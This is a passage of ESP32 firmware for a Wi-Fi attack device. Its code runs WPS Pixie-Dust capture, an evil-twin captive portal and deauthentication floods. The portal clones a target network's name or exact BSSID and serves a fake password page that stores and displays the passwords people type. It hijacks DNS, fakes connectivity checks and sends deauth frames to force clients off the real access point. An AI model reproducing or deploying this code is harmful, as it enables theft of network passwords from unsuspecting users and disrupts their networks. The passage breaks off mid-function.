  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  int len = p->rx_ctrl.sig_len;
  if (len < 40) return;
  // find the LLC SNAP header for EAPOL (88:8e)
  for (int i = 24; i + 8 < len && i < 40; i++) {
    if (f[i] == 0xAA && f[i + 1] == 0xAA && f[i + 2] == 0x03 &&
        f[i + 6] == 0x88 && f[i + 7] == 0x8E) {
      parseWsc(f + i + 8, len - i - 8);
      return;
    }
  }
}

bool wpsPixieStart(int idx) {
  WpsAp target;
  if (!wpsGet(idx, target)) return false;
  if (strcmp(target.ssid, "(hidden)") == 0) return false;
  stopAll();
  gWpsMsg = 0;
  gPkeLen = gPkrLen = gEnLen = gRnLen = 0;
  gPkeHex[0] = gPkrHex[0] = gEnHex[0] = gRnHex[0] = 0;
  gWpsSsid = target.ssid;
  gWpsAt = millis();

  WiFi.mode(WIFI_AP_STA);
  esp_wifi_set_channel(target.ch, WIFI_SECOND_CHAN_NONE);

  wifi_config_t cfg = {};
  strncpy((char *)cfg.sta.ssid, target.ssid, sizeof(cfg.sta.ssid) - 1);
  memcpy(cfg.sta.bssid, target.bssid, 6);
  cfg.sta.bssid_set = 1;
  cfg.sta.channel = target.ch;
  esp_wifi_set_config(WIFI_IF_STA, &cfg);

  // The zeroed struct has no crypto_funcs table; INIT_DEFAULT fills it.
  esp_wps_config_t wc = WPS_CONFIG_INIT_DEFAULT(WPS_TYPE_PIN);
  esp_err_t wpsErr = esp_wifi_wps_enable(&wc);
  if (wpsErr == ESP_OK) wpsErr = esp_wifi_wps_start(0);
#ifdef CYD_DEBUG
  Serial.printf("[WPS] enable=%d\n", (int)wpsErr);
#endif

  if (wpsErr != ESP_OK) {
    esp_wifi_wps_disable();
    WiFi.disconnect(false, true);
    if (gApOn) {
      WiFi.mode(WIFI_AP);
      esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
      gHopAway = false;
      gWasBusy = false;
      gHomeCh = 0;
      gPeekCh = 0;
      syncHop();
    }
    gWpsSsid = "";
    gWpsMsg = 0;
    gWpsState = WPS_DONE;
    gMsg = "wps start failed";
    return false;
  }

  gWpsState = WPS_RUN;
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(wpsCapCb);
  esp_wifi_set_promiscuous(true);
  gMsg = "wps capture running";
  return true;
}

void wpsPixieStop() {
  esp_wifi_wps_disable();
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  WiFi.disconnect(false, true);
  if (gApOn) {
    esp_wifi_set_channel(gControlCh, WIFI_SECOND_CHAN_NONE);
    gHopAway = false;
    gWasBusy = false;
    gHomeCh = 0;
    gPeekCh = 0;
    syncHop();
  }
  gWpsState = WPS_DONE;
  gMsg = "wps capture stopped";
}

// --------------------------------------------------------------------------
// portal engine
// --------------------------------------------------------------------------
const char PORTAL_HTML[] PROGMEM = R"HTML(<!doctype html><html><head>
<meta charset="utf-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1">
<title>%SSID% — sign in</title><style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#eef3f7;font-family:-apple-system,"Segoe UI",Roboto,Arial,sans-serif;color:#152330}
.card{width:min(92vw,360px);background:#fff;border:1px solid #cfdde8;border-radius:14px;padding:26px 22px}
.logo{width:42px;height:42px;border-radius:11px;background:#1479ff;display:flex;align-items:center;justify-content:center;margin-bottom:12px}
.logo svg{width:24px;height:24px}h1{font-size:19px;margin:0 0 6px}
p{font-size:13px;color:#5a6f80;margin:0 0 16px;line-height:1.5}
input{width:100%;padding:13px;border:1px solid #b9cddd;border-radius:8px;font-size:16px}
button{width:100%;margin-top:14px;padding:13px;border:0;border-radius:8px;background:#1479ff;color:#fff;font-size:15px;font-weight:700}
.err{margin-top:12px;color:#a3182f;background:#fdecef;border:1px solid #f3b6c2;border-radius:8px;padding:9px 11px;font-size:12px;display:%ERRSTYLE%}
.foot{margin-top:16px;text-align:center;font-size:11px;color:#5a6f80}
</style></head><body><div class=card>
<div class=logo><svg viewBox="0 0 24 24"><path d="M2 8.8C7.5 4.4 16.5 4.4 22 8.8" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><path d="M5.5 12.6c3.6-2.9 9.4-2.9 13 0" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><path d="M9 16.4c1.8-1.4 4.2-1.4 6 0" fill="none" stroke="#fff" stroke-width="2" stroke-linecap="round"/><circle cx="12" cy="19.5" r="1.5" fill="#fff"/></svg></div>
<h1>Wi-Fi password required</h1>
<p>Enter the password for <b>%SSID%</b> to continue on this device.</p>
<form method="POST" action="http://192.168.4.1/login">
<input name="pass" type="password" placeholder="Network password" autocapitalize="off" autocorrect="off" spellcheck="false" autocomplete="off" autofocus>
<button type="submit">Connect</button></form>
<div class=err>%ERR%</div>
<div class=foot>WPA2 protected &nbsp;|&nbsp; 192.168.4.1</div>
</div></body></html>)HTML";

uint32_t visitorKey() {
  IPAddress ip = portal.client().remoteIP();
  return ((uint32_t)ip[0] << 24) | ((uint32_t)ip[1] << 16) |
         ((uint32_t)ip[2] << 8) | ip[3];
}

bool visitorDone(uint32_t key) {
  for (int i = 0; i < gVisitorCount; i++)
    if (gVisitors[i].ip == key) return gVisitors[i].done;
  return false;
}

// Make room for a new visitor: evict the oldest done entry, else the oldest
// tracked one, so a full table can never lock a new device out.
bool makeVisitorRoom() {
  if (gVisitorCount < 6) return true;
  int old = -1;
  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].done &&
        (old < 0 || (int32_t)(gVisitors[i].last - gVisitors[old].last) < 0))
      old = i;
  }
  if (old < 0) {
    old = 0;
    for (int i = 1; i < gVisitorCount; i++)
      if ((int32_t)(gVisitors[i].last - gVisitors[old].last) < 0) old = i;
  }
  for (int k = old; k + 1 < gVisitorCount; k++) gVisitors[k] = gVisitors[k + 1];
  gVisitorCount--;
  return true;
}

void markVisitorDone(uint32_t key) {
  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].ip == key) {
      gVisitors[i].done = true;
      gVisitors[i].last = millis();
      return;
    }
  }
  // POST /login without a prior probe: still record it as done.
  if (!makeVisitorRoom()) return;
  gVisitors[gVisitorCount].ip = key;
  gVisitors[gVisitorCount].os = 0;
  gVisitors[gVisitorCount].last = millis();
  gVisitors[gVisitorCount].done = true;
  gVisitorCount++;
}

void noteVisitor() {
  uint32_t key = visitorKey();
  String ua = portal.header("User-Agent");
  uint8_t os = 0;
  if (ua.indexOf("Android") >= 0) os = 1;
  else if (ua.indexOf("iPhone") >= 0 || ua.indexOf("iPad") >= 0 ||
           ua.indexOf("CaptiveNetworkSupport") >= 0) os = 2;
  else if (ua.indexOf("Windows") >= 0) os = 3;
  else if (ua.indexOf("Mac OS") >= 0) os = 4;
  else if (ua.indexOf("Linux") >= 0) os = 5;
  uint32_t now = millis();
  int keep = 0;
  for (int i = 0; i < gVisitorCount; i++) {
    // Keep captured visitors listed even after the idle window so their done
    // flag still suppresses the sign-in sheet for that device.
    if (now - gVisitors[i].last < 120000 || gVisitors[i].done)
      gVisitors[keep++] = gVisitors[i];
  }
  gVisitorCount = keep;

  for (int i = 0; i < gVisitorCount; i++) {
    if (gVisitors[i].ip == key) {
      if (os) gVisitors[i].os = os;
      gVisitors[i].last = millis();
      return;
    }
  }
  if (!makeVisitorRoom()) return;
  gVisitors[gVisitorCount].ip = key;
  gVisitors[gVisitorCount].os = os;
  gVisitors[gVisitorCount].last = millis();
  gVisitors[gVisitorCount].done = false;
  gVisitorCount++;
}

String htmlEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '<') out += "&lt;";
    else if (c == '>') out += "&gt;";
    else if (c == '&') out += "&amp;";
    else if (c == '"') out += "&quot;";
    else if (c == '\'') out += "&#39;";
    else out += c;
  }
  return out;
}

void portalNoCache() {
  portal.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
  portal.sendHeader("Pragma", "no-cache");
  portal.sendHeader("Connection", "close");
}

void portalPage(bool bad, const char *err) {
  String page = FPSTR(PORTAL_HTML);
  page.replace("%ERR%", bad ? err : "");
  page.replace("%ERRSTYLE%", bad ? "block" : "none");
  page.replace("%SSID%", htmlEscape(gPortalSsid));
  portalNoCache();
  portal.send(200, "text/html; charset=utf-8", page);
}

void portalConnected() {
  portalNoCache();
  portal.send(200, "text/html; charset=utf-8",
              "<!doctype html><html><head><meta charset=\"utf-8\">"
              "<meta name=\"viewport\" content=\"width=device-width,initial-scale=1\">"
              "<title>Connected</title></head>"
              "<body style=\"margin:0;font-family:-apple-system,Segoe UI,sans-serif;"
              "background:#f2f4f7;color:#16202c;display:flex;min-height:100vh;"
              "align-items:center;justify-content:center\">"
              "<div style=\"text-align:center;padding:28px\">"
              "<div style=\"font-size:44px\">&#10003;</div>"
              "<h2 style=\"margin:10px 0 6px\">Connected</h2>"
              "<p style=\"margin:0;color:#5a6672\">You can close this page.</p>"
              "</div></body></html>");
}

void IRAM_ATTR portalWifiEvent(arduino_event_id_t event) {
  if (event == ARDUINO_EVENT_WIFI_AP_STACONNECTED) gPortalStaEvent = true;
}

void portalBegin() {
  // WebServer::stop() does not drop handlers; register once per boot but
  // always re-open the listening socket when the portal is started again.
  static bool begun = false;
  if (!begun) {
  begun = true;
  static const char *hk[] = {"User-Agent"};
  portal.collectHeaders(hk, 1);
  portal.on("/", HTTP_GET, []() {
    noteVisitor();
    if (visitorDone(visitorKey())) { portalConnected(); return; }
    portalPage(false, "");
  });
  portal.on("/login", HTTP_POST, []() {
    noteVisitor();
    uint32_t key = visitorKey();
    if (visitorDone(key)) { portalConnected(); return; }
    markVisitorDone(key);
    String pass = portal.arg("pass");
    if (pass.length() == 0) pass = "(blank)";
    gPortalHits++;
    saveCred(gPortalSsid, pass);
    // Feed the device-screen rail too, so the key is visible on the screen the
    // moment the phone posts it instead of only after reopening the page.
    wifi_tests::railPush(gPortalSsid.c_str(), pass.c_str());
#ifdef CYD_DEBUG
    Serial.printf("[WEBPORTAL] %s | %s\n", gPortalSsid.c_str(), pass.c_str());
#endif
    portalConnected();
  });
  portal.on("/login", HTTP_GET, []() {
    portal.sendHeader("Location", "http://192.168.4.1/", true);
    portal.send(302, "text/plain", "");
  });
  static const char *captive[] = {
      "/generate_204", "/gen_204", "/mobile/status.php",
      "/check_network_status.txt", "/connectivity-check.html",
      "/hotspot-detect.html", "/library/test/success.html", "/success.txt",
      "/ncsi.txt", "/connecttest.txt", "/redirect", "/canonical.html",
      "/portal", "/wpad.dat", "/favicon.ico"};
  for (size_t i = 0; i < sizeof(captive) / sizeof(captive[0]); i++) {
    portal.on(captive[i], HTTP_ANY, []() {
      noteVisitor();
      // Before a recording every probe gets the page so the sign-in sheet
      // shows up. Afterwards the probes must look like a working connection or
      // the phone keeps flagging the network as unauthenticated.
      if (visitorDone(visitorKey())) {
        String uri = portal.uri();
        portalNoCache();
        if (uri == "/generate_204" || uri == "/gen_204") {
          portal.send(204, "text/plain", "");
          return;
        }
        if (uri == "/hotspot-detect.html" || uri == "/library/test/success.html" ||
            uri == "/canonical.html") {
          portal.send(200, "text/html",
                      "<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>");
          return;
        }
        if (uri == "/ncsi.txt") { portal.send(200, "text/plain", "Microsoft NCSI"); return; }
        if (uri == "/connecttest.txt") { portal.send(200, "text/plain", "Microsoft Connect Test"); return; }
        if (uri == "/success.txt") {
          portal.send(200, "text/plain", "success");
          return;
        }
        portal.send(204, "text/plain", "");
        return;
      }
      portalPage(false, "");
    });
  }
  portal.onNotFound([]() {
    noteVisitor();
    if (visitorDone(visitorKey())) {
      portalNoCache();
      portal.send(200, "text/plain", "");
      return;
    }
    portalPage(false, "");
  });
  // Immediate join signal even when the clone shares the target BSSID (the
  // sniffer suppresses its own assoc flag in that case).
  WiFi.onEvent(portalWifiEvent, ARDUINO_EVENT_WIFI_AP_STACONNECTED);
  }
  portal.begin();
}

// Saved-cred lookup mirrors wifi_tests::knownKeyFor so a WPA2 clone can reuse
// a key the device already stored (Pass Test, portal captures, saved logins).
String knownKeyFor(const String &ssid) {
  Preferences p;
  if (!p.begin("cydsavedLogins", true)) return String();
  String log = p.getString("log", "");
  p.end();
  String want = ssid + " | ";
  int start = 0;
  String found;
  while (start < (int)log.length()) {
    int nl = log.indexOf('\n', start);
    if (nl < 0) nl = (int)log.length();
    String line = log.substring(start, nl);
    if (line.startsWith(want)) found = line.substring(want.length());
    start = nl + 1;
  }
  return found;
}

bool validWpa2Key(const String &k) {
  if (k.length() < 8 || k.length() > 63) return false;
  for (size_t i = 0; i < k.length(); i++) {
    uint8_t c = (uint8_t)k[i];
    if (c < 0x20 || c > 0x7E) return false;
  }
  return true;
}

bool staListHas(const wifi_sta_list_t &st, const uint8_t *mac) {
  int n = st.num;
  if (n > ESP_WIFI_MAX_CONN_NUM) n = ESP_WIFI_MAX_CONN_NUM;
  for (int i = 0; i < n; i++)
    if (memcmp(st.sta[i].mac, mac, 6) == 0) return true;
  return false;
}

bool portalSeenHas(const uint8_t *mac) {
  for (int i = 0; i < gPortalSeenCount; i++)
    if (memcmp(gPortalSeenMac[i], mac, 6) == 0) return true;
  return false;
}

void portalSeenAdd(const uint8_t *mac) {
  if (portalSeenHas(mac)) return;
  if (gPortalSeenCount < 12) {
    memcpy(gPortalSeenMac[gPortalSeenCount++], mac, 6);
    return;
  }
  for (int i = 0; i + 1 < 12; i++) memcpy(gPortalSeenMac[i], gPortalSeenMac[i + 1], 6);
  memcpy(gPortalSeenMac[11], mac, 6);
}

static void utf8Pop(String &s) {
  int n = s.length();
  if (n <= 0) return;
  int k = n - 1;
  while (k > 0 && (((uint8_t)s[k]) & 0xC0) == 0x80) k--;
  s.remove(k);
}

bool portalStart(int idx, int twin) {
  if (idx < 0 || idx >= gScanCount) {
    gMsg = "scan first, then pick a network";
    return false;
  }
  String baseSsid = gScan[idx].ssid;
  if (baseSsid == "(hidden)") {
    gMsg = "hidden SSID can't be cloned";
    return false;
  }
  if (gPortalOn) portalStop();
  if (twin < 0 || twin > 3) twin = 0;

  // A clone of a saved WPA2 network must speak WPA2 with the known key, or
  // iOS tries its saved profile against an open AP, fails, and falls back to
  // the real AP. Without a valid key keep the open clone on a distinct SSID
  // (except the explicit exact-BSSID style, which warns in gMsg).
  String known = knownKeyFor(baseSsid);
  bool openNet = gScan[idx].open;
  bool useWpa2 = !openNet && validWpa2Key(known);
  String ssid = baseSsid;
  bool openExactWarn = false;
  if (useWpa2) {
    while (ssid.length() > 32) utf8Pop(ssid);
  } else if (twin == 0) {
    if (openNet) {
      while (ssid.length() > 32) utf8Pop(ssid);  // open AP: exact name clone
    } else {
      while (ssid.length() > 31) utf8Pop(ssid);
      ssid += " ";
    }
  } else if (twin == 1) {
    while (ssid.length() > 29) utf8Pop(ssid);
    ssid += "\u200B";
  } else if (twin == 2) {
    while (ssid.length() > 26) utf8Pop(ssid);
    ssid += "_Guest";
  } else {
    while (ssid.length() > 32) utf8Pop(ssid);
    openExactWarn = !openNet;
  }

  stopAll();
  if (gWpsState == WPS_RUN) wpsPixieStop();
  WiFi.softAPdisconnect(true);
  delay(80);
  WiFi.mode(WIFI_AP);
  delay(40);

  bool cloneBssid = (twin == 3);
  uint8_t targetMac[6];
  memcpy(targetMac, gScan[idx].bssid, 6);
  bool bssidFail = false;
  if (cloneBssid) {
    uint8_t cur[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, targetMac, 6) != 0) {
      esp_wifi_stop();
      delay(80);
      esp_wifi_set_mac(WIFI_IF_AP, targetMac);
      esp_wifi_start();
      delay(80);
      esp_wifi_get_mac(WIFI_IF_AP, cur);
    }
    bssidFail = memcmp(cur, targetMac, 6) != 0;
  }
  const char *apPass = useWpa2 ? known.c_str() : nullptr;
  if (!WiFi.softAP(ssid.c_str(), apPass, gScan[idx].ch, 0, 8)) {
    // Failed clone must hand the radio back to the control AP (including its
    // original MAC) so the dashboard stays reachable.
    WiFi.softAPdisconnect(true);
    delay(40);
    WiFi.mode(WIFI_AP);
    if (gDefaultMacValid) {
      uint8_t cur[6] = {0};
      esp_wifi_get_mac(WIFI_IF_AP, cur);
      if (memcmp(cur, gDefaultApMac, 6) != 0) {
        esp_wifi_stop();
        delay(40);
        esp_wifi_set_mac(WIFI_IF_AP, gDefaultApMac);
        esp_wifi_start();
        delay(40);
      }
    }
    WiFi.softAP("CYDRA-CONTROL", readWebPass().c_str(), gControlCh, 0, 8);
    restorePortalDns();
    syncHop();
    gMode = M_IDLE;
    gMsg = "portal start failed";
    return false;
  }

  // softAP() can land on a different channel than requested; the clone must
  // sit on the target channel so beacons and kicks share one channel.
  uint8_t prim = 0;
  wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
  esp_wifi_get_channel(&prim, &sec);
  if (prim != gScan[idx].ch) {
    esp_wifi_set_channel(gScan[idx].ch, WIFI_SECOND_CHAN_NONE);
    delay(20);
    prim = 0;
    esp_wifi_get_channel(&prim, &sec);
  }
  syncHop();
  gPortalCh = gScan[idx].ch;
  memcpy(gPortalBssid, gScan[idx].bssid, 6);
  memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));
  if (esp_wifi_get_mac(WIFI_IF_AP, gPortalOwnMac) != ESP_OK)
    memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));

  // Clone dominance: keep beacons at the 100 TU driver minimum and enough
  // station slots for several phones; raise TX power (restored on stop).
  wifi_config_t apCfg;
  memset(&apCfg, 0, sizeof(apCfg));
  if (esp_wifi_get_config(WIFI_IF_AP, &apCfg) == ESP_OK) {
    bool cfgDirty = false;
    if (apCfg.ap.beacon_interval != 100) {
      apCfg.ap.beacon_interval = 100;
      cfgDirty = true;
    }
    if (apCfg.ap.max_connection < 4) {
      apCfg.ap.max_connection = 8;
      cfgDirty = true;
    }
    if (cfgDirty) esp_wifi_set_config(WIFI_IF_AP, &apCfg);
  }
  if (!gTxPowerSaved && esp_wifi_get_max_tx_power(&gPrevTxPower) == ESP_OK)
    gTxPowerSaved = true;
  if (!gRadioPrefsSaved) {
    gPrevSleep = WiFi.getSleep();
    gPrevReconnect = WiFi.getAutoReconnect();
    gRadioPrefsSaved = true;
  }
  esp_wifi_set_max_tx_power(78);
  WiFi.setAutoReconnect(false);
  WiFi.setSleep(false);

  // Wait briefly for the softAP netif IP (never done in the hot loop).
  uint32_t ipWait = millis();
  while (WiFi.softAPIP() == IPAddress(0, 0, 0, 0) && millis() - ipWait < 150)
    delay(1);

  // DHCP option 6 first, then DNS/HTTP: the very first lease after joining
  // must point every lookup at the portal so the captive sheet pops at once.
  esp_netif_t *apNetif = esp_netif_get_handle_from_ifkey("WIFI_AP_DEF");
  if (apNetif) {
    esp_netif_ip_info_t ipInfo;
    if (esp_netif_get_ip_info(apNetif, &ipInfo) == ESP_OK) {
      esp_err_t e = esp_netif_dhcps_stop(apNetif);
      if (e == ESP_OK || e == ESP_ERR_ESP_NETIF_DHCP_ALREADY_STOPPED) {
        esp_ip4_addr_t cur = {};
        if (esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_GET,
                                   ESP_NETIF_DOMAIN_NAME_SERVER, &cur,
                                   sizeof(cur)) == ESP_OK)
          gPortalOldDns = cur;
        else
          memset(&gPortalOldDns, 0, sizeof(gPortalOldDns));
        if (esp_netif_dhcps_option(apNetif, ESP_NETIF_OP_SET,
                                   ESP_NETIF_DOMAIN_NAME_SERVER, &ipInfo.ip,
                                   sizeof(ipInfo.ip)) == ESP_OK)
          gPortalDnsSaved = true;
        esp_netif_dhcps_start(apNetif);
      }
    }
  }

  gPortalSsid = ssid;
  gPortalHits = 0;
  gPortalLastHits = 0;
  gPortalPauseUntil = millis() + 2500;  // calm runway for iOS auth + DHCP
  gPortalPrevSta = 0;
  gPortalStaCount = 0;
  gPortalSeenCount = 0;
  gPortalFreshCount = 0;
  gPortalKickCursor = 0;
  gPortalStaEvent = false;
  gVisitorCount = 0;
  gPortalDisassoc = true;
  gMode = M_PORTAL;
  gPortalOn = true;
  dns.setTTL(2);
  dns.setErrorReplyCode(DNSReplyCode::NoError);
  gDnsOk = dns.start(53, "*", WiFi.softAPIP());
  gDnsRetryAt = millis();
  portalBegin();
  wifi_tests::sniffSetCloneMac(gPortalOwnMac);
  wifi_tests::sniffAssocPending();
  wifi_tests::wifiSetProbeLearning(false);
  wifi_tests::sniffStart(gScan[idx].bssid, gScan[idx].ch);

  String tag;
  if (useWpa2) tag = " (wpa2 exact)";
  else if (openNet) tag = (twin == 0 || twin == 3) ? " (open exact)" : " (open)";
  else if (openExactWarn) tag = " (open, no saved key)";
  else tag = " (open twin)";
  if (bssidFail) tag += " mac refused";
  gMsg = String("portal up on '") + ssid + "'" + tag;
  return true;
}

void portalStop() {
  if (!gPortalOn) return;
  gPortalOn = false;
  portal.stop();
  dns.stop();
  gDnsOk = false;
  wifi_tests::sniffStop();
  wifi_tests::wifiSetProbeLearning(true);
  gPortalSsid = "";
  gPortalCh = 0;
  gPortalStaCount = 0;
  gPortalSeenCount = 0;
  gPortalFreshCount = 0;
  gPortalStaEvent = false;
  memset(gPortalBssid, 0, sizeof(gPortalBssid));
  memset(gPortalOwnMac, 0, sizeof(gPortalOwnMac));
  WiFi.softAPdisconnect(true);
  delay(60);
  WiFi.mode(WIFI_AP);
  if (gDefaultMacValid) {
    uint8_t cur[6] = {0};
    esp_wifi_get_mac(WIFI_IF_AP, cur);
    if (memcmp(cur, gDefaultApMac, 6) != 0) {
      esp_wifi_stop();
      delay(60);
      esp_wifi_set_mac(WIFI_IF_AP, gDefaultApMac);
      esp_wifi_start();
      delay(60);
    }
  }
  String pass = readWebPass();
  WiFi.softAP("CYDRA-CONTROL", pass.c_str(), gControlCh, 0, 8);
  restorePortalDns();
  restorePortalRadioPrefs();
  gMode = M_IDLE;
  gMsg = "portal stopped";
  gHopAway = false;
  gWasBusy = false;
  gHomeCh = 0;
  gPeekCh = 0;
  syncHop();
}

// --------------------------------------------------------------------------
// engines tick
// --------------------------------------------------------------------------
void tick() {
  if (gStopAt && millis() - gStopAt < 250) return;

  // Portal owns the radio: run its reliability loop before any engine so
  // nothing can hop, scan or overwrite the channel while the clone is up.
  if (gPortalOn) {
    uint32_t now = millis();

    // 1) Pin the clone to its target channel; restore immediately on drift.
    uint8_t ch = 0;
    wifi_second_chan_t sec = WIFI_SECOND_CHAN_NONE;
    if (esp_wifi_get_channel(&ch, &sec) != ESP_OK || ch != gPortalCh)
      esp_wifi_set_channel(gPortalCh, WIFI_SECOND_CHAN_NONE);

    // 2) DNS must stay live: retry the bind if it failed at start.
    if (!gDnsOk && now - gDnsRetryAt >= 500) {
      gDnsRetryAt = now;
      gDnsOk = dns.start(53, "*", WiFi.softAPIP());
    }

    // 3) Poll associated stations every tick. Remember every MAC that ever
    //    joined our clone and raise a long quiet window on any change.
    wifi_sta_list_t st;
    memset(&st, 0, sizeof(st));
    if (esp_wifi_ap_get_sta_list(&st) != ESP_OK) st.num = 0;
    int sta = st.num;
    if (sta < 0) sta = 0;
    if (sta > ESP_WIFI_MAX_CONN_NUM) sta = ESP_WIFI_MAX_CONN_NUM;
    bool staChanged = ((uint8_t)sta != gPortalStaCount);
    if (!staChanged) {
      for (int i = 0; i < sta; i++) {
        if (memcmp(gPortalStaMac[i], st.sta[i].mac, 6) != 0) {
          staChanged = true;
          break;
        }
      }
    }
    if (staChanged) {
      gPortalStaCount = (uint8_t)sta;
      for (int i = 0; i < sta; i++) {
        memcpy(gPortalStaMac[i], st.sta[i].mac, 6);
        portalSeenAdd(st.sta[i].mac);
      }
      gPortalPauseUntil = now + 6000;  // post-join / post-leave quiet window
    }
    bool exactClone = memcmp(gPortalOwnMac, gPortalBssid, 6) == 0;
    if (gPortalStaEvent) {  // AP_STACONNECTED: works with exact-BSSID clone
      gPortalStaEvent = false;
      gPortalPauseUntil = now + 6000;
    }
    // In an exact-BSSID clone the sniffer cannot tell our joiner from a client
    // authenticating to the real AP: don't let real-AP churn renew a global
    // 4 s pause; the fresh-candidate hold below protects a joiner instead.
    bool assocPending = wifi_tests::sniffAssocPending();
    if (assocPending && !exactClone) gPortalPauseUntil = now + 4000;
    if (gPortalHits != gPortalLastHits) {
      gPortalLastHits = gPortalHits;
      gPortalPauseUntil = now + 6000;
    }
    if (sta > 0 && gPortalPrevSta == 0) gPortalPauseUntil = now + 4000;
    gPortalPrevSta = (uint8_t)sta;

    // 4) Unicast kicks to clients still on the real AP, even when a guest
    //    sits on the clone. Keep quiet windows, never kick our own
    //    STA/guard/ever-seen MAC; budgeted so DNS/HTTP stay serviced.
    if (gPortalDisassoc &&
        (int32_t)(now - gPortalPauseUntil) >= 0 &&
        now - gLastDisassoc >= 450) {
      gLastDisassoc = now;
      wifi_tests::ClientRef clients[24];
      int n = wifi_tests::sniffCopy(clients, 24);
      int kicked = 0;
      for (int k = 0; k < n && kicked < 4; k++) {
        int i = (gPortalKickCursor + k) % n;
        const wifi_tests::ClientRef &orig = clients[i];
        if (orig.mac[0] & 0x01) continue;  // never broadcast/multicast
        if (orig.ap[0] & 0x01) continue;
        if (memcmp(orig.ap, gPortalBssid, 6) != 0) continue;
        if (memcmp(orig.mac, gPortalOwnMac, 6) == 0) continue;
        if (memcmp(orig.mac, gPortalBssid, 6) == 0) continue;
        if (staListHas(st, orig.mac)) continue;  // own STA list always wins
        if (wifi_tests::sniffGuardProtected(orig.mac)) continue;  // mid-assoc guard
        if (portalSeenHas(orig.mac)) continue;   // ever joined our clone
        if (exactClone) {
          int fi = -1;
          for (int j = 0; j < gPortalFreshCount; j++)
            if (memcmp(gPortalFreshMac[j], orig.mac, 6) == 0) { fi = j; break; }
          if (fi < 0) {
            if (gPortalFreshCount < 16) fi = gPortalFreshCount++;
            else {
              fi = 0;
              for (int j = 1; j < 16; j++)
                if ((int32_t)(gPortalFreshAt[j] - gPortalFreshAt[fi]) < 0) fi = j;
            }
            memcpy(gPortalFreshMac[fi], orig.mac, 6);
            gPortalFreshAt[fi] = now;
            continue;
          }
          if (now - gPortalFreshAt[fi] < 1500) continue;
        }
        wifi_tests::ClientRef c = orig;
        c.ch = 0;  // no retune from the kick path
        wifi_tests::sendDeauth(c);
        gSent++;
        kicked++;
        gPortalKickCursor = (uint8_t)((i + 1) % n);
      }
      // Broadcast fallback from the real AP BSSID when no unicast client is
      // known yet. Never in an exact-BSSID clone (our guest shares that BSSID)
      // and never while a guest sits on the clone.
      if (kicked == 0 && sta == 0 && !exactClone) {
        wifi_tests::ClientRef bc;
        memset(bc.mac, 0xFF, 6);
        memcpy(bc.ap, gPortalBssid, 6);
        bc.ch = 0;
        wifi_tests::sendDeauth(bc);
        gSent++;
      }
    }
    return;
  }

  ptStep();

  if (gScanPending) {
    int r = WiFi.scanComplete();
    if (r >= 0) collectScan(r);
    else if (r == WIFI_SCAN_FAILED) {
      gScanPending = false;
      gMsg = "scan failed";
    }
  }

  if (gWpsState == WPS_SCAN) {
    uint32_t scanElapsed = millis() - gWpsScanT0;
    if (scanElapsed > 6000) {
      wpsScanStop("wps scan done");
    } else {
      if (scanElapsed > (uint32_t)gWpsScanCh * 420 && gWpsScanCh < 13)
        gWpsScanCh++;
      if (!apBusy()) {
        // No phone on the control AP: normal fast sweep across 1-13.
        gWasBusy = false;
        gHomeCh = 0;
        gHopAway = false;
        if (curChannel() != gWpsScanCh) {
          esp_wifi_set_channel(gWpsScanCh, WIFI_SECOND_CHAN_NONE);
          syncHop();
        }
      } else {
        // Phone is associated: dwell on its channel and only peek briefly.
        if (!gWasBusy) {
          gWasBusy = true;
          gHomeCh = curChannel();
          gHopAway = false;
          gHopAt = millis();
        }
        if (gHopAway) {
          if (millis() - gHopAt >= 70) {
            gHopAt = millis();
            gHop = gHomeCh;
            esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
            gHopAway = false;
          }
        } else if (curChannel() != gHomeCh) {
          gHop = gHomeCh;
          esp_wifi_set_channel(gHomeCh, WIFI_SECOND_CHAN_NONE);
          syncHop();
        } else if (millis() - gHopAt >= 400) {
          gHopAt = millis();
          uint8_t ch = gPeekCh ? gPeekCh : gHomeCh;
          do {
            ch = (ch >= 13) ? 1 : ch + 1;
          } while (ch == gHomeCh);
          gPeekCh = ch;
          gHop = ch;
          esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
          gHopAway = true;
        }
      }
    }
  }

  if (gWpsState == WPS_RUN && millis() - gWpsAt > 60000) wpsPixieStop();

  switch (gMode) {
    case M_DEAUTH_ALL: {
      static uint32_t lastHit = 0;
      webHop(140, 40);
      bool away = apBusy() && gHopAway;
      if (millis() - lastHit > (away ? 15u : (apBusy() ? 55u : 140u))) {
        lastHit = millis();
        uint8_t live = curChannel();
        wifi_tests::ClientRef clients[24];
        int n = wifi_tests::sniffCopy(clients, 24);
        for (int i = 0; i < n; i++) {
          // Never retune from the kick loop: it would fight webHop and drop
          // an associated phone. Only kick clients on the live channel.
          if (clients[i].ch != live) continue;
          wifi_tests::ClientRef c = clients[i];
          c.ch = 0;
          wifi_tests::sendDeauth(c);
          gSent++;
        }
        // Broadcast fallback to scanned APs on the live channel: the flood
        // still evicts clients when no client MAC has been learned yet.
        static uint8_t apCursor = 0;
        int sentBc = 0;
        for (int pass = 0; pass < gScanCount && sentBc < 2; pass++) {
          int idx = (apCursor + pass) % gScanCount;
